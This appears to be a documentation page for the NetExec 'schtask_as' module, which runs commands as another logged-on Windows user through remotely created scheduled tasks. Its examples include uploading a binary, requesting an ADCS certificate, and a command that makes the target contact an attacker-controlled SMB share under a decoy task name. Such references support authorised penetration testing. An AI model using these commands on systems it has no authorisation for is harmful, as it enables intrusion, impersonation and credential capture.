# schtask_as

`Admin-tier` · protocols: `smb` · category: Privilege Escalation

Remotely execute a scheduled task as a logged on user

- **Phase:** `execution`
- **Requires:** admin-cred
- **Produces:** shell

## Opsec

Creates a scheduled task bound to a logged-on user's session (audit events for task creation/run).

## Notes

Runs a command as another logged-on user via a scheduled task, an alternative to impersonate/pi.

## Module options

```text
CMD            Command to execute
USER           User to execute command as
BINARY         OPTIONAL: Upload the binary to be executed by CMD
TASK           OPTIONAL: Set a name for the scheduled task name
FILE           OPTIONAL: Set a name for the command output file
LOCATION       OPTIONAL: Set a location for the command output file (e.g. 'C:\\Windows\\Temp\\')
SILENTCOMMAND  OPTIONAL: Do not retrieve output
CA             OPTIONAL: Set the Certificate Authority name to ask the certificate from (i.e: SERVER\\CA_NAME)
TEMPLATE       OPTIONAL: Set the name of the template to request a certificate from

Example:
-------
nxc smb <ip> -u <user> -p <password> -M schtask_as -o USER=Administrator CMD=whoami
nxc smb <ip> -u <user> -p <password> -M schtask_as -o USER=Administrator CMD='bin.exe --option' BINARY=bin.exe
nxc smb <ip> -u <user> -p <password> -M schtask_as -o USER=Administrator CMD='dir \\<attacker-ip>\pwn' TASK='Legit Task' SILENTCOMMAND='True'
nxc smb <ip> -u <user> -p <password> -M schtask_as -o USER=Administrator CMD=certreq CA='ADCS\whiteflag-ADCS-CA' TEMPLATE=User
```

## Example

```bash
nxc smb <target> -u user -p pass -M schtask_as
```

Source: `nxc/modules/schtask_as.py` (252 lines)